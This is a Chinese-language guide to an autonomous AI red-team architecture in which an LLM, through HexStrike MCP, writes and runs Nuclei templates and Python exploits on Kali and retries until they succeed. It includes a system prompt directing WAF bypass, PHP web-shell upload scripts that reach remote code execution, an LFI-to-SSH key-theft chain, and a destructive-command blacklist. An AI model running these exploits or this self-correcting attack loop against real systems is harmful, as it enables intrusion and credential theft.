# AI 自主攻防架構 - HexStrike MCP 完整指南

> **版本**: 1.0  
> **建立日期**: 2026-07-27  
> **維護者**: CK Chiu  
> **架構**: Cherry Studio + Ollama/DeepSeek + HexStrike MCP + Kali Linux

**[🏠 返回主筆記](../../資安維運與漏洞總筆記.md)** | **[📑 返回索引](../../導覽索引.md)**

---

## 📋 目錄

- [架構概述](#架構概述)
- [核心能力](#核心能力)
- [環境準備](#環境準備)
- [實戰流程](#實戰流程)
- [最佳實踐](#最佳實踐)
- [安全控制](#安全控制)

---

## 架構概述

### 整體架構圖

```
┌──────────────────────────────────────────┐
│              操控入口 (Trigger)           │
│  [Mac Cherry Studio]  或  [Telegram Bot] │
└────────────────────┬─────────────────────┘
                     │
                     ▼
┌──────────────────────────────────────────┐
│             決策大腦 (AI Model)           │
│      你的 Ollama 自建模型 / DeepSeek     │
└────────────────────┬─────────────────────┘
                     │ (MCP Protocol)
                     ▼
┌──────────────────────────────────────────┐
│           執行橋梁 (HexStrike MCP)       │
└────────────────────┬─────────────────────┘
                     │
  ┌──────────────────┼──────────────────────────┐
  ▼                  ▼                          ▼
┌─────────────┐  ┌─────────────┐  ┌──────────────────┐
│ 基礎滲透工具 │  │ 動態 PoC 生成│  │ 0-Day 源碼分析   │
│(Nmap/Gobuster)│  │ (AI + Nuclei)│  │(Code Review Agent)│
└─────────────┘  └─────────────┘  └──────────────────┘
```

### 核心突破

傳統資安工具最怕遇到**自訂系統或未知漏洞**（因為資料庫裡沒有現成 PoC）。

本架構的核心在於讓 AI 建立一個「**分析 ➔ 撰寫 PoC/Exploit ➔ 透過 MCP 寫入 Kali ➔ 執行驗證 ➔ 讀取報錯 ➔ 自動修復代碼**」的閉環。

---

## HexStrike MCP + Nuclei 整合運作原理

### MCP 是什麼？

```
MCP（Model Context Protocol）= AI 模型與外部工具之間的「標準化溝通橋梁」

Cherry Studio（AI）  ←→  HexStrike MCP Server  ←→  Kali Linux 工具
     （大腦）                  （翻譯官）                  （手腳）
```

MCP 讓 AI 可以像呼叫函數一樣直接操作 Kali 上的工具，而不只是輸出文字。

---

### 完整訊號流程

```
使用者輸入：「掃描 target.com 有沒有 Log4Shell」
        │
        ▼
┌──────────────────────────────────────────────────────┐
│  Step 1：AI 決策（Cherry Studio）                     │
│  分析請求 → 決定呼叫 Nuclei 掃描 CVE-2021-44228       │
└─────────────────────┬────────────────────────────────┘
                      │ 發出 MCP 指令（JSON）
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 2：MCP 翻譯（HexStrike MCP Server）             │
│  {                                                    │
│    "tool": "execute_command",                         │
│    "args": {                                          │
│      "command": "nuclei -u target.com                 │
│                  -t cves/2021/CVE-2021-44228.yaml"   │
│    }                                                  │
│  }                                                    │
└─────────────────────┬────────────────────────────────┘
                      │ SSH / API 傳送到 Kali
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 3：Kali 執行                                    │
│  $ nuclei -u target.com -t cves/2021/CVE-2021-44228  │
│                                                       │
│  輸出：[CRITICAL] CVE-2021-44228 [target.com]        │
└─────────────────────┬────────────────────────────────┘
                      │ 回傳結果給 AI
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 4：AI 分析結果                                  │
│  確認有 Log4Shell → 決定下一步（寫 Exploit）          │
└──────────────────────────────────────────────────────┘
```

---

### 三個核心 MCP 工具

| MCP 工具 | 作用 | 對應場景 |
|---------|------|---------|
| `execute_command` | 在 Kali 執行任意指令 | 執行 `nuclei -u target.com -t cves/` |
| `write_file` | 在 Kali 寫入檔案 | 把 AI 生成的 YAML 模板寫到磁碟 |
| `read_file` | 讀取 Kali 上的檔案 | 讀取 Nuclei 的 JSON 輸出結果 |

---

### 最關鍵：AI 動態生成 Nuclei 模板（無現成模板時）

這是 HexStrike MCP 的真正威力——當 Nuclei 模板庫沒有對應模板時，AI **自己寫一個**：

```
使用者：「target.com 的 /api/v1/debug 端點洩漏了環境變數，幫我驗證」
        │
        ▼
AI 思考：「模板庫沒有這個自訂漏洞，我來寫一個」
        │
        ▼ MCP write_file
        │
Kali 磁碟寫入：/opt/ai_exploits/nuclei_templates/debug_api.yaml
        │
        ▼ MCP execute_command
        │
Kali 執行：nuclei -t /opt/ai_exploits/nuclei_templates/debug_api.yaml -u target.com
        │
        ▼ 回傳結果
        │
AI 回報：「✅ 漏洞確認，已提取到 DB_PASSWORD: admin123」
```

### 傳統 vs HexStrike MCP 效率對比

```
傳統方式（人工）：
  人 → 手動寫模板 → 手動執行 → 手動看結果 → 手動決定下一步
  耗時：30-60 分鐘

HexStrike MCP（AI 自主）：
  人說一句話 → AI 自動寫模板 → 自動執行 → 自動分析 → 自動決定下一步
  耗時：2-3 分鐘
```

---

## HexStrike MCP + Nuclei 整合運作原理

### MCP 是什麼？

```
MCP（Model Context Protocol）= AI 模型與外部工具之間的標準化溝通橋梁

Cherry Studio（AI）  ←→  HexStrike MCP Server  ←→  Kali Linux 工具
     （大腦）                  （翻譯官）                  （手腳）
```

MCP 讓 AI 可以像呼叫函數一樣直接操作 Kali 上的工具，而不只是輸出文字。例如 AI 可以要求 MCP 在 Kali 上執行 `nuclei`、把自訂 YAML 模板寫入檔案、讀取掃描結果，再根據結果決定下一步。

---

### Nuclei YAML 模板是什麼？

Nuclei 的核心不是傳統意義上的程式，而是一份份 **YAML 掃描模板**。模板會告訴 Nuclei：

1. 要打哪個 URL 或 API 路徑
2. 使用 GET、POST 或其他 HTTP 方法
3. 要帶哪些 Header、Cookie、Body 或 Payload
4. 看到什麼回應內容、狀態碼或外帶互動，就判斷漏洞存在
5. 是否從回應中擷取敏感資料，例如 Token、密碼、版本號

簡單說：

```
Nuclei YAML 模板 = 一份「漏洞檢測規則」
```

---

### 為什麼 AI 要把 YAML 模板寫到磁碟？

因為 Nuclei 執行時通常需要指定模板檔案：

```bash
nuclei -u https://target.com -t custom-template.yaml
```

所以當 AI 臨時產生一個自訂漏洞檢測規則時，必須先透過 MCP 的 `write_file` 工具，把規則存成 `.yaml` 檔案，例如：

```bash
/opt/ai_exploits/nuclei_templates/debug_api.yaml
```

然後再透過 MCP 的 `execute_command` 工具執行：

```bash
nuclei -u https://target.com -t /opt/ai_exploits/nuclei_templates/debug_api.yaml
```

這就是「AI 把 YAML 模板寫到磁碟」的意思。

---

### YAML 模板裡面實際寫什麼？

以下是一個偵測 Debug API 洩漏環境變數的簡化範例：

```yaml
id: custom-debug-api-exposure

info:
  name: Custom Debug API Exposure
  author: ai-agent
  severity: high
  description: Detect exposed debug API leaking environment information.

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/debug"

    matchers:
      - type: word
        words:
          - "environment_variables"
          - "DB_PASSWORD"
        condition: and
```

#### `id`：模板唯一識別碼

```yaml
id: custom-debug-api-exposure
```

代表這個檢測規則的名稱，方便後續搜尋、維護與報告引用。

#### `info`：漏洞基本資訊

```yaml
info:
  name: Custom Debug API Exposure
  author: ai-agent
  severity: high
```

代表漏洞名稱、作者與嚴重性。Nuclei 輸出時會顯示這些資訊。

#### `http`：要送出的 HTTP 請求

```yaml
http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/debug"
```

代表 Nuclei 會對目標送出：

```http
GET /api/v1/debug HTTP/1.1
Host: target.com
```

其中 `{{BaseURL}}` 是 Nuclei 的變數，執行時會自動替換成你指定的目標網址。

#### `matchers`：判斷漏洞成立的條件

```yaml
matchers:
  - type: word
    words:
      - "environment_variables"
      - "DB_PASSWORD"
    condition: and
```

意思是：如果 HTTP 回應內容同時出現 `environment_variables` 與 `DB_PASSWORD`，Nuclei 就判定這個目標存在 Debug API 資訊洩漏風險。

---

### AI + MCP + Nuclei 的完整訊號流程

```
使用者輸入：「掃描 target.com 是否有 Debug API 洩漏」
        │
        ▼
┌──────────────────────────────────────────────────────┐
│  Step 1：AI 決策                                      │
│  分析需求後，判斷這不是標準 CVE，而是自訂 API 檢測     │
└─────────────────────┬────────────────────────────────┘
                      │
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 2：AI 產生 Nuclei YAML 模板                     │
│  內容包含：路徑 /api/v1/debug、判斷字串 DB_PASSWORD    │
└─────────────────────┬────────────────────────────────┘
                      │ MCP write_file
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 3：HexStrike MCP 寫入 Kali 磁碟                  │
│  /opt/ai_exploits/nuclei_templates/debug_api.yaml     │
└─────────────────────┬────────────────────────────────┘
                      │ MCP execute_command
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 4：Kali 執行 Nuclei                              │
│  nuclei -u https://target.com -t debug_api.yaml       │
└─────────────────────┬────────────────────────────────┘
                      │ 回傳 stdout / stderr
                      ▼
┌──────────────────────────────────────────────────────┐
│  Step 5：AI 分析結果                                  │
│  若命中 matcher → 回報漏洞；若未命中 → 調整模板再測    │
└──────────────────────────────────────────────────────┘
```

---

### 傳統人工流程 vs AI MCP 流程

| 流程 | 傳統方式 | AI + MCP 方式 |
|------|----------|---------------|
| 發現可疑 API | 人工瀏覽與分析 | AI 根據回應特徵判斷 |
| 撰寫 Nuclei 模板 | 人工寫 YAML | AI 自動生成 YAML |
| 儲存模板 | 人工存檔 | MCP `write_file` 寫入 Kali |
| 執行掃描 | 人工敲指令 | MCP `execute_command` 執行 |
| 看結果 | 人工讀輸出 | AI 自動解析 stdout/stderr |
| 修正模板 | 人工修改 | AI 根據錯誤自動修正 |

---

### 關鍵理解

```
AI 不是取代 Nuclei。
AI 是幫 Nuclei 動態產生規則、執行規則、解析結果、修正規則。

Nuclei = 掃描引擎
YAML = 掃描規則
HexStrike MCP = AI 操作 Kali 工具的橋梁
AI Model = 決定要掃什麼、怎麼掃、結果代表什麼
```

---

## 核心能力

### AI Agent 的三大能力

| 能力 | 說明 | 實現方式 |
|------|------|---------|
| **動態武器生成** | 根據目標特徵即時撰寫 Nuclei YAML 或 Python Exploit | MCP `write_file` + 模板引擎 |
| **自主執行驗證** | 在 Kali 上執行自己寫的腳本並獲取結果 | MCP `execute_command` |
| **代碼自愈機制** | 分析執行錯誤並自動修正程式碼重新執行 | Error Feedback Loop |

### 閉環工作流程

```
[發現漏洞點] ➔ [AI 寫出 exp.py] ➔ [MCP 傳至 Kali 執行]
                     ▲                     │
                     │ (失敗/報錯)          ▼ (回傳 Traceback)
                     └─────── [AI 分析修正]
```

---

## 環境準備

### 1. Kali Linux 端設定

#### 建立 AI 武器庫目錄

```bash
# 建立專門儲存 AI 生成武器的目錄
mkdir -p /opt/ai_exploits/nuclei_templates
mkdir -p /opt/ai_exploits/python_scripts
mkdir -p /opt/ai_exploits/logs

# 設定權限
chmod 755 /opt/ai_exploits
```

#### 安裝必要依賴

```bash
# Python 滲透測試常用庫
pip install requests pwntools urllib3 asyncio aiohttp beautifulsoup4 --break-system-packages

# 安裝 Nuclei（如果尚未安裝）
go install -v github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest

# 更新 Nuclei 模板庫
nuclei -update-templates
```

#### HexStrike MCP Server 必要功能

確保 HexStrike MCP Server 暴露以下兩個核心能力：

1. **`write_file`** / **`create_script`**  
   允許 AI 將產生的 `.yaml` 或 `.py` 代碼寫入 Kali 磁碟

2. **`execute_command`** / **`run_bash`**  
   允許 AI 執行剛寫好的腳本或呼叫工具

---

### 2. Cherry Studio 端設定

#### System Prompt（系統提示詞）

在 Cherry Studio 中建立專用助手，並設定以下 System Prompt：

```text
你是一位進階紅隊 Exploitation 專家。當現有工具無法滿足漏洞利用需求時，你具備動態開發工具的能力：

1. [Nuclei 模板開發規範]：
   - 當發現特定 API 或服務特徵時，請直接編寫標準的 Nuclei YAML 語法。
   - 使用 MCP 的檔案寫入工具，將模板存至 `/opt/ai_exploits/nuclei_templates/custom_poc.yaml`。
   - 呼叫 nuclei 執行該自訂模板並驗證結果。

2. [Python Exploit 開發與自主修復規範]：
   - 撰寫 Python 腳本（使用 requests, pwntools 或 asyncio）進行漏洞利用。
   - 將腳本存至 `/opt/ai_exploits/python_scripts/exp.py` 並執行。
   - 若執行後出現 Traceback 錯誤或 Payload 未生效，請分析 Output/Error，直接修正代碼後重新寫入並二次執行，直到突破為止。

3. [代碼自愈機制]：
   - 每次執行失敗後，分析錯誤訊息（如 HTTP 403、ModuleNotFoundError、Syntax Error）
   - 自動調整程式碼（如改變編碼方式、繞過 WAF、修正語法）
   - 重新寫入檔案並二次執行
   - 最多嘗試 3 次，每次都記錄失敗原因與修正方法

4. [安全限制]：
   - 所有檔案操作限制在 `/opt/ai_exploits/` 目錄內
   - 不得修改系統檔案或執行破壞性指令
   - 執行前向使用者確認目標授權
```

---

## 實戰流程

### 流程 1：AI 自動撰寫與執行 Nuclei 模板

#### 場景

模型發現目標網站包含一個未公開 CVE 的自訂框架，或特定邏輯漏洞。

#### 運作鏈條

**1. 分析階段**

AI 發現 `/api/v1/debug` 接口回傳了敏感資訊：

```http
GET /api/v1/debug HTTP/1.1
Host: target.com

HTTP/1.1 200 OK
{
  "environment_variables": {
    "DB_PASSWORD": "admin123",
    "API_KEY": "sk-xxx"
  }
}
```

**2. 產生 YAML**

AI 在內部生成 Nuclei 模板：

```yaml
id: custom-api-information-disclosure

info:
  name: Custom Debug API Exposure
  author: AI-RedTeam
  severity: high
  description: |
    目標系統的 /api/v1/debug 端點暴露了環境變數，
    包含資料庫密碼與 API 金鑰
  
  tags: exposure,api,custom

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/debug"
    
    matchers-condition: and
    matchers:
      - type: word
        words:
          - "environment_variables"
          - "DB_PASSWORD"
        condition: and
      
      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: db_password
        regex:
          - '"DB_PASSWORD":\s*"([^"]+)"'
```

**3. MCP 呼叫**

AI 自動發送 MCP 指令：

```python
# AI 內部執行的動作（使用者看不到）
mcp.write_file(
    path="/opt/ai_exploits/nuclei_templates/debug_api.yaml",
    content=yaml_content
)

mcp.execute_command(
    command="nuclei -t /opt/ai_exploits/nuclei_templates/debug_api.yaml -u http://target.com -silent"
)
```

**4. 回饋**

AI 取得 Nuclei 輸出：

```
[HIGH] Custom Debug API Exposure [http://target.com/api/v1/debug]
  [db_password] admin123
```

並向使用者回報：

> ✅ 驗證成功！目標系統的 Debug API 確實暴露敏感資訊。  
> 已提取到資料庫密碼：`admin123`  
> 
> 自訂 Nuclei 模板已儲存至：`/opt/ai_exploits/nuclei_templates/debug_api.yaml`

---

### 流程 2：AI 自主開發與糾錯 Python Exploit

#### 場景

任意檔案上傳漏洞，但有 WAF 防護。

#### 使用者輸入

```
目標 192.168.1.50:8080/upload 存在任意檔案上傳漏洞，但 WAF 會擋掉 .php 副檔名與 <?php 關鍵字。
請幫我寫一個 Python 腳本嘗試多種繞過（如大小寫混淆、.phtml、短標籤與多重編碼），實測並幫我拿到命令執行的結果。
```

#### AI 自主執行步驟

**第 1 次嘗試（失敗）**

AI 寫出基本繞過腳本 `exp_v1.py`：

```python
import requests

url = "http://192.168.1.50:8080/upload"
files = {
    'file': ('shell.php', '<?php system($_GET["cmd"]); ?>', 'image/jpeg')
}

r = requests.post(url, files=files)
print(r.text)
```

執行結果：

```
HTTP 403 Forbidden
WAF blocked: Invalid file extension
```

**第 2 次嘗試（部分成功）**

AI 分析錯誤，修改副檔名繞過：

```python
import requests

url = "http://192.168.1.50:8080/upload"

# 嘗試多種副檔名繞過
extensions = ['phtml', 'php3', 'php5', 'phar']

for ext in extensions:
    files = {
        'file': (f'shell.{ext}', '<?php system($_GET["cmd"]); ?>', 'image/jpeg')
    }
    r = requests.post(url, files=files)
    print(f"[{ext}] Status: {r.status_code}")
    if r.status_code == 200:
        print(f"✅ Success with .{ext}")
        break
```

執行結果：

```
[phtml] Status: 403
[php3] Status: 403
[php5] Status: 200
✅ Success with .php5
```

但命令執行測試失敗（伺服器未解析 `.php5`）。

**第 3 次嘗試（成功）**

AI 判斷需要結合 Null Byte 截斷與短標籤：

```python
import requests

url = "http://192.168.1.50:8080/upload"

# 使用 .jpg%00.php 繞過檢查 + 短標籤繞過關鍵字
payload = '<? system($_GET["c"]); ?>'

files = {
    'file': ('shell.jpg\x00.php', payload, 'image/jpeg')
}

r = requests.post(url, files=files)

if r.status_code == 200:
    # 嘗試執行命令
    upload_path = r.text.split('Uploaded to: ')[1].strip()
    cmd_url = f"http://192.168.1.50:8080{upload_path}?c=id"
    result = requests.get(cmd_url)
    print(f"✅ RCE Success!\n{result.text}")
```

執行結果：

```
✅ RCE Success!
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**AI 回報給使用者**

> 🎯 突破成功！經過 3 次嘗試，最終使用 Null Byte 截斷 + 短標籤成功繞過 WAF。
> 
> **最終 Exploit**：`/opt/ai_exploits/python_scripts/exp_v3.py`
> 
> **命令執行 URL**：`http://192.168.1.50:8080/uploads/shell.jpg?c=id`
> 
> **失敗嘗試記錄**：
> 1. 基本 `.php` 上傳 → WAF 403
> 2. 多副檔名測試（`.php5` 通過上傳但無法執行）
> 3. Null Byte + 短標籤 → 成功 RCE

---

## 最佳實踐

### 1. 環境隔離

```bash
# 建立專用使用者（可選）
useradd -m -s /bin/bash ai-redteam
chown -R ai-redteam:ai-redteam /opt/ai_exploits

# 限制 MCP 執行權限（在 HexStrike 配置中）
allowed_paths:
  - /opt/ai_exploits/*
forbidden_commands:
  - rm -rf /
  - mkfs
  - dd if=/dev/zero
```

### 2. 依賴管理

```bash
# 建立 requirements.txt
cat > /opt/ai_exploits/requirements.txt << EOF
requests>=2.31.0
pwntools>=4.11.0
urllib3>=2.0.0
aiohttp>=3.9.0
beautifulsoup4>=4.12.0
paramiko>=3.4.0
scapy>=2.5.0
EOF

# 安裝
pip install -r /opt/ai_exploits/requirements.txt --break-system-packages
```

### 3. 日誌記錄

```bash
# 所有 AI 生成的腳本執行都記錄
cat > /opt/ai_exploits/run_with_log.sh << 'EOF'
#!/bin/bash
SCRIPT=$1
LOGFILE="/opt/ai_exploits/logs/$(basename $SCRIPT .py)_$(date +%Y%m%d_%H%M%S).log"

echo "[$(date)] Executing: $SCRIPT" | tee -a $LOGFILE
python3 $SCRIPT 2>&1 | tee -a $LOGFILE
echo "[$(date)] Exit code: $?" | tee -a $LOGFILE
EOF

chmod +x /opt/ai_exploits/run_with_log.sh
```

### 4. 成果管理

```bash
# 建立成功 Exploit 資料庫
mkdir -p /opt/ai_exploits/successful_exploits

# AI 成功突破後自動備份
cat > /opt/ai_exploits/archive_success.sh << 'EOF'
#!/bin/bash
EXPLOIT=$1
TARGET=$2
mkdir -p /opt/ai_exploits/successful_exploits/${TARGET}
cp ${EXPLOIT} /opt/ai_exploits/successful_exploits/${TARGET}/
echo "[$(date)] ${TARGET} - ${EXPLOIT}" >> /opt/ai_exploits/successful_exploits/history.log
EOF

chmod +x /opt/ai_exploits/archive_success.sh
```

---

## 安全控制

### 權限管理矩陣

| 操作 | 允許路徑 | 禁止路徑 | 控制方式 |
|------|---------|---------|---------|
| 寫入檔案 | `/opt/ai_exploits/*` | `/etc/`, `/usr/`, `/bin/` | MCP 配置白名單 |
| 執行命令 | Nuclei, Python, Nmap | `rm`, `dd`, `mkfs` | 命令黑名單 |
| 網路連線 | 測試目標 IP | 內部網段（可選） | 防火牆規則 |

### 審計與監控

```bash
# 啟用 auditd 監控 AI 操作
cat > /etc/audit/rules.d/ai-redteam.rules << EOF
-w /opt/ai_exploits/ -p wa -k ai_activity
-a always,exit -F arch=b64 -S execve -F path=/usr/bin/python3 -k ai_exec
EOF

service auditd restart

# 查看 AI 活動
ausearch -k ai_activity -ts recent
```

### 緊急中斷

```bash
# 建立緊急停止腳本
cat > /opt/ai_exploits/emergency_stop.sh << 'EOF'
#!/bin/bash
echo "🚨 Emergency Stop Triggered"
pkill -9 -f "python3 /opt/ai_exploits"
pkill -9 -f "nuclei"
echo "All AI processes terminated"
EOF

chmod +x /opt/ai_exploits/emergency_stop.sh
```

---

## 進階場景

### Scenario 1：自動化 0-Day 挖掘

```
[使用者]：請對 https://target.com 進行全面掃描，
         如果發現任何自訂 API 端點，自動撰寫 Fuzzing 腳本並執行。

[AI 執行]：
  1. Nmap 掃描 → 發現 8443 自訂 API 端點
  2. 生成 Nuclei 模板探測 API 結構
  3. 發現未授權的 /api/admin/users 端點
  4. 撰寫 Python 腳本進行 Fuzzing
  5. 觸發 SQL 注入漏洞
  6. 自動生成最終 Exploit 並驗證
```

### Scenario 2：跨協定攻擊鏈

```
[使用者]：目標 10.10.10.50 開放 SSH(22) 和 HTTP(80)，
         嘗試從 Web 突破後橫向移動到 SSH。

[AI 執行]：
  1. Web 掃描發現 LFI 漏洞
  2. 讀取 /etc/passwd 與 /home/user/.ssh/id_rsa
  3. 撰寫 Python 腳本使用竊取的私鑰登入 SSH
  4. 成功取得 Shell 並回報
```

---

## 故障排除

### 常見問題

| 問題 | 原因 | 解決方案 |
|------|------|---------|
| `ModuleNotFoundError` | Python 庫未安裝 | `pip install <module>` |
| `Permission denied` | MCP 權限不足 | 檢查 Kali 檔案權限 |
| `nuclei: command not found` | Nuclei 未安裝或不在 PATH | 重新安裝並設定環境變數 |
| AI 無法寫入檔案 | MCP 配置問題 | 檢查 HexStrike 配置檔 |

---

## 參考資源

### 工具連結

- **Nuclei**: https://github.com/projectdiscovery/nuclei
- **Pwntools**: https://github.com/Gallopsled/pwntools
- **Cherry Studio**: https://cherry-ai.com/

### 相關文件

- [Burp Suite 實戰使用手冊](../../tools/Burp-Suite-實戰使用手冊.md)
- [資安檢測工具完整對照表](../../tools/資安檢測工具完整對照表.md)

---

**文件狀態**：✅ 完整版  
**建立日期**：2026-07-27  
**維護者**：CK Chiu  
**版本**：1.0

---

**[🏠 返回主筆記](../../資安維運與漏洞總筆記.md)** | **[📑 返回索引](../../導覽索引.md)**
